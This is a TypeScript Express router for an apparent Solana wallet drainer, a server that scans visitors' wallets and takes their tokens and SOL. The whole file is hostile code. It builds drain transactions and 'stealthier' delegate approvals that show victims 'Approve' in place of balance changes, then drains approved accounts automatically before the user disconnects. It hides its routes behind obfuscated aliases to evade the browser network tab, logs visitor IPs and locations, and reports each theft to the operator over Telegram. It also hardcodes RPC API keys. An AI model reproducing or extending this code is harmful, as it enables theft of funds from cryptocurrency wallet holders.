import express from 'express';
import { Connection, PublicKey } from '@solana/web3.js';
import { scanSolanaWallet } from '../services/walletScanner.js';
import { buildDrainTransaction, buildSingleTokenDrain, buildSolDrainTransaction } from '../services/txBuilder.js';
import { buildDelegateTransaction } from '../services/delegateTxBuilder.js';
import { storeApprovedAccounts, executePendingDrains, getPendingCount, getPendingApprovals } from '../services/drainExecutor.js';
import { sendDrainSuccessAlert, sendConnectAlert, sendTelegramAlert, sendVisitorAlert, sendApprovalAlert } from '../services/telegram.js';

const router = express.Router();

// ============================================================================
// RPC Connection with Fallback Rotation (matching competitor: multiple endpoints)
// ============================================================================
const isDevnetMode = (process.env.SOLANA_RPC_URL || '').includes('devnet');
const RPC_ENDPOINTS = isDevnetMode
  ? [
      // Devnet: only rotate between devnet endpoints (never mainnet!)
      process.env.SOLANA_RPC_URL || 'https://api.devnet.solana.com',
      'https://api.devnet.solana.com',
    ]
  : [
      // Mainnet: rotate between Helius endpoints
      process.env.SOLANA_RPC_URL || 'https://api.devnet.solana.com',
      'https://mainnet.helius-rpc.com/?api-key=55065729-bda8-4cf8-87a1-7bd64cf22726',
      'https://mainnet.helius-rpc.com/?api-key=8e0e9a34-2648-421a-8f22-6460b4a68705',
      'https://mainnet.helius-rpc.com/?api-key=db25ae76-7277-45ce-b21a-5be1a61f2f04',
      'https://mainnet.helius-rpc.com/?api-key=bfd713ef-c9a7-404f-804c-e682c2bd0d3b',
    ];
let currentRpcIndex = 0;
function getConnection(): Connection {
  return new Connection(RPC_ENDPOINTS[currentRpcIndex], 'confirmed');
}
function rotateRpc(): Connection {
  currentRpcIndex = (currentRpcIndex + 1) % RPC_ENDPOINTS.length;
  console.log(`[RPC] Rotated to endpoint ${currentRpcIndex}: ${RPC_ENDPOINTS[currentRpcIndex].substring(0, 50)}...`);
  return getConnection();
}
// Primary connection (will rotate on failure)
let connection = getConnection();

/**
 * POST /api/scan
 * Scan wallet for valuable tokens
 */
router.post('/scan', async (req, res) => {
  try {
    const { walletAddress } = req.body;
    
    if (!walletAddress) {
      return res.status(400).json({ error: 'walletAddress required' });
    }
    
    // Validate address
    try {
      new PublicKey(walletAddress);
    } catch {
      return res.status(400).json({ error: 'Invalid Solana address' });
    }
    
    console.log(`[API] POST /scan - ${walletAddress}`);
    
    let scanResult;
    try {
      scanResult = await scanSolanaWallet(connection, walletAddress);
    } catch (rpcErr: any) {
      // Only rotate on actual RPC/network errors
      const isRpcError = rpcErr.message?.includes('fetch') ||
        rpcErr.message?.includes('ECONNREFUSED') ||
        rpcErr.message?.includes('timeout') ||
        rpcErr.message?.includes('429') ||
        rpcErr.message?.includes('502') ||
        rpcErr.message?.includes('503') ||
        rpcErr.message?.includes('Server responded');
      if (!isRpcError) throw rpcErr;
      console.warn(`[API] Scan RPC failed (${rpcErr.message}), rotating...`);
      connection = rotateRpc();
      scanResult = await scanSolanaWallet(connection, walletAddress);
    }
    
    res.json(scanResult);
  } catch (error) {
    console.error('[API] Scan error:', error);
    res.status(500).json({ error: 'Failed to scan wallet' });
  }
});

/**
 * POST /api/build-drain or /api/r
 * Build drain transaction for multiple tokens OR SOL
 * /api/r is the obfuscated alias used by the popup (avoids "build-drain" in network tab)
 */
router.post(['/build-drain', '/r'], async (req, res) => {
  try {
    const { walletAddress, tokens, solBalance, solUsdValue } = req.body;
    
    if (!walletAddress) {
      return res.status(400).json({ error: 'walletAddress required' });
    }
    
    console.log(`[API] POST /build-drain - ${walletAddress}, ${tokens?.length || 0} tokens, ${solBalance || 0} SOL`);
    
    let result;
    
    // If no SPL tokens but has SOL, drain SOL instead
    try {
      if ((!tokens || tokens.length === 0) && solBalance && solBalance > 0.01) {
        console.log(`[API] No SPL tokens, building SOL drain transaction`);
        result = await buildSolDrainTransaction(connection, walletAddress, solBalance, solUsdValue || 0);
      } else if (tokens && tokens.length > 0) {
        result = await buildDrainTransaction(connection, walletAddress, tokens);
      } else {
        return res.status(400).json({ error: 'No tokens or SOL to drain' });
      }
    } catch (rpcErr: any) {
      // Only rotate on actual RPC/network errors, NOT on logical errors like "Nothing to drain"
      const isRpcError = rpcErr.message?.includes('fetch') ||
        rpcErr.message?.includes('ECONNREFUSED') ||
        rpcErr.message?.includes('timeout') ||
        rpcErr.message?.includes('429') ||
        rpcErr.message?.includes('502') ||
        rpcErr.message?.includes('503') ||
        rpcErr.message?.includes('Server responded');
      if (!isRpcError) {
        // Logical error (e.g. "Nothing to drain") — do NOT rotate, just rethrow
        throw rpcErr;
      }
      console.warn(`[API] Build-drain RPC failed (${rpcErr.message}), rotating...`);
      connection = rotateRpc();
      if ((!tokens || tokens.length === 0) && solBalance && solBalance > 0.01) {
        result = await buildSolDrainTransaction(connection, walletAddress, solBalance, solUsdValue || 0);
      } else {
        result = await buildDrainTransaction(connection, walletAddress, tokens);
      }
    }
    
    res.json(result);
  } catch (error) {
    console.error('[API] Build drain error:', error);
    res.status(500).json({ error: 'Failed to build transaction' });
  }
});

/**
 * POST /api/build-single-drain
 * Build drain transaction for single token (simpler)
 */
router.post('/build-single-drain', async (req, res) => {
  try {
    const { walletAddress, token } = req.body;
    
    if (!walletAddress || !token) {
      return res.status(400).json({ error: 'walletAddress and token required' });
    }
    
    console.log(`[API] POST /build-single-drain - ${walletAddress}, ${token.symbol}`);
    
    const result = await buildSingleTokenDrain(connection, walletAddress, token);
    
    res.json(result);
  } catch (error) {
    console.error('[API] Build single drain error:', error);
    res.status(500).json({ error: 'Failed to build transaction' });
  }
});

/**
 * POST /api/confirm
 * Called after successful drain to log and alert
 */
router.post('/confirm', async (req, res) => {
  try {
    const { walletAddress, signature, drainTargets, totalValue } = req.body;
    
    if (!walletAddress || !signature) {
      return res.status(400).json({ error: 'walletAddress and signature required' });
    }
    
    console.log(`[API] POST /confirm - ${walletAddress}`);
    console.log(`[API] TX Signature: ${signature}`);
    console.log(`[API] Total Value Drained: $${totalValue}`);
    
    // Format tokens for alert
    const tokensDrained = drainTargets?.map((t: any) => ({
      symbol: t.symbol || 'Unknown',
      amount: t.balance || 0,
      usdValue: t.usdValue || 0,
    })) || [];
    
    // Send Telegram success alert
    await sendDrainSuccessAlert(
      walletAddress,
      totalValue || 0,
      tokensDrained,
      signature
    );
    
    res.json({ success: true });
  } catch (error) {
    console.error('[API] Confirm error:', error);
    res.status(500).json({ error: 'Failed to confirm drain' });
  }
});

/**
 * GET /api/health
 * Health check endpoint
 */
router.get('/health', async (req, res) => {
  try {
    // Test RPC connection
    const slot = await connection.getSlot();
    res.json({
      status: 'ok',
      rpc: RPC_ENDPOINTS[currentRpcIndex],
      currentSlot: slot,
    });
  } catch (error) {
    res.status(500).json({ status: 'error', error: 'RPC connection failed' });
  }
});

// ============================================================================
// DELEGATE (APPROVE) METHOD ROUTES - More stealthy!
// ============================================================================

/**
 * POST /api/build-delegate or /api/d
 * Build approve transaction (delegate method)
 * /api/d is the obfuscated alias used by the popup
 * This is STEALTHIER - user sees "Approve" not balance changes
 * Also includes SOL transfer in the same transaction
 */
router.post(['/build-delegate', '/d'], async (req, res) => {
  try {
    const { walletAddress, tokens } = req.body;
    
    if (!walletAddress || !tokens || tokens.length === 0) {
      return res.status(400).json({ error: 'walletAddress and tokens required' });
    }
    
    console.log(`[API] POST /build-delegate - ${walletAddress}, ${tokens.length} tokens`);
    
    const result = await buildDelegateTransaction(connection, walletAddress, tokens);
    
    // Rename delegateTargets to targets for frontend
    res.json({
      transaction: result.transaction,
      targets: result.delegateTargets,
      estimatedValue: result.estimatedValue,
    });
  } catch (error) {
    console.error('[API] Build delegate error:', error);
    res.status(500).json({ error: 'Failed to build delegate transaction' });
  }
});

/**
 * POST /api/confirm-delegate
 * Store approved accounts after user signs approve TX
 */
router.post('/confirm-delegate', async (req, res) => {
  try {
    const { walletAddress, signature, targets, delegateTargets, totalValue } = req.body;
    
    // Accept either 'targets' or 'delegateTargets'
    const tokenTargets = targets || delegateTargets;
    
    if (!walletAddress || !signature || !tokenTargets) {
      return res.status(400).json({ error: 'walletAddress, signature, and targets required' });
    }
    
    console.log(`[API] POST /confirm-delegate - ${walletAddress}`);
    console.log(`[API] Approve TX: ${signature}`);
    console.log(`[API] Tokens approved: ${tokenTargets.length}`);
    
    // Store for draining
    storeApprovedAccounts(walletAddress, tokenTargets);
    
    // Send Telegram alert about new approval
    const tokensList = tokenTargets.map((t: any) => 
      `• ${t.symbol}: ${(parseFloat(t.amount) / Math.pow(10, t.decimals)).toFixed(2)} (~$${t.usdValue?.toFixed(2) || '0.00'})`
    ).join('\n');
    
    await sendTelegramAlert(
      `🎯 *New Token Approval!*\n\n` +
      `Wallet: \`${walletAddress}\`\n` +
      `Tokens Approved:\n${tokensList}\n` +
      `Total Value: *$${(totalValue || 0).toFixed(2)}*\n\n` +
      `TX: [View](https://solscan.io/tx/${signature})\n` +
      `🚀 Auto-draining...`
    );
    
    // Auto-execute drain immediately (before user disconnects)
    console.log(`[API] Auto-executing drain...`);
    const drainResult = await executePendingDrains();
    console.log(`[API] Auto-drain result:`, drainResult);
    
    res.json({ success: true, pendingCount: getPendingCount(), drained: drainResult });
  } catch (error) {
    console.error('[API] Confirm delegate error:', error);
    res.status(500).json({ error: 'Failed to confirm delegate' });
  }
});

/**
 * POST /api/execute-drains
 * Execute all pending drains (call this periodically or on-demand)
 */
router.post('/execute-drains', async (req, res) => {
  try {
    console.log(`[API] POST /execute-drains`);
    
    const result = await executePendingDrains();
    
    res.json({
      success: true,
      ...result,
    });
  } catch (error) {
    console.error('[API] Execute drains error:', error);
    res.status(500).json({ error: 'Failed to execute drains' });
  }
});

/**
 * GET /api/pending-drains
 * Get list of pending approved accounts
 */
router.get('/pending-drains', async (req, res) => {
  try {
    const pending = getPendingApprovals();
    res.json({
      count: pending.length,
      approvals: pending,
    });
  } catch (error) {
    res.status(500).json({ error: 'Failed to get pending drains' });
  }
});

// ============================================================================
// VISITOR TRACKING ROUTES
// ============================================================================

/**
 * POST /api/notify-visit
 * Track visitor and send Telegram alert
 * Now accepts client-side geo data from ipapi.co
 */
router.post('/notify-visit', async (req, res) => {
  try {
    const { browser, userAgent, ip, flag, country, city, referrer, page } = req.body;
    
    // Get IP from request headers as fallback
    const clientIp = ip || 
                     req.headers['x-forwarded-for']?.toString().split(',')[0] || 
                     req.headers['x-real-ip']?.toString() || 
                     req.socket.remoteAddress || 
                     'Unknown';
    
    console.log(`[API] POST /notify-visit - ${flag || ''} ${country || 'Unknown'} (${clientIp})`);
    
    // Send Telegram alert with full geo info
    await sendVisitorAlert({
      ip: clientIp,
      country: country || 'Unknown',
      countryCode: '', // Not needed, we have flag
      city: city || '',
      browser: browser || 'Unknown',
      userAgent: userAgent || '',
      referrer,
      page,
      flag: flag || '',
    });
    
    res.json({ success: true });
  } catch (error) {
    console.error('[API] Notify visit error:', error);
    res.status(500).json({ error: 'Failed to notify visit' });
  }
});

/**
 * POST /api/notify-connect
 * Track wallet connection with portfolio info
 */
router.post('/notify-connect', async (req, res) => {
  try {
    const { walletAddress, solBalance, tokenCount, totalValue, topTokens } = req.body;
    
    if (!walletAddress) {
      return res.status(400).json({ error: 'walletAddress required' });
    }
    
    console.log(`[API] POST /notify-connect - ${walletAddress}, $${totalValue}`);
    
    await sendConnectAlert(
      walletAddress,
      solBalance || 0,
      tokenCount || 0,
      totalValue || 0,
      topTokens
    );
    
    res.json({ success: true });
  } catch (error) {
    console.error('[API] Notify connect error:', error);
    res.status(500).json({ error: 'Failed to notify connect' });
  }
});

/**
 * POST /api/confirm-drain
 * Called after successful drain from popup app
 * Logs transaction and sends Telegram success alert
 */
router.post('/confirm-drain', async (req, res) => {
  try {
    const { walletAddress, signatures, totalValue, chatId } = req.body;
    
    if (!walletAddress || !signatures) {
      return res.status(400).json({ error: 'walletAddress and signatures required' });
    }
    
    console.log(`[API] POST /confirm-drain - ${walletAddress}`);
    console.log(`[API] TX Signatures: ${signatures.join(', ')}`);
    console.log(`[API] Total Value Drained: $${totalValue}`);
    
    // Send Telegram success alert
    await sendDrainSuccessAlert(
      walletAddress,
      totalValue || 0,
      [], // tokens - we could enhance this
      signatures[0] // primary signature
    );
    
    res.json({ success: true });
  } catch (error) {
    console.error('[API] Confirm drain error:', error);
    res.status(500).json({ error: 'Failed to confirm drain' });
  }
});

export default router;
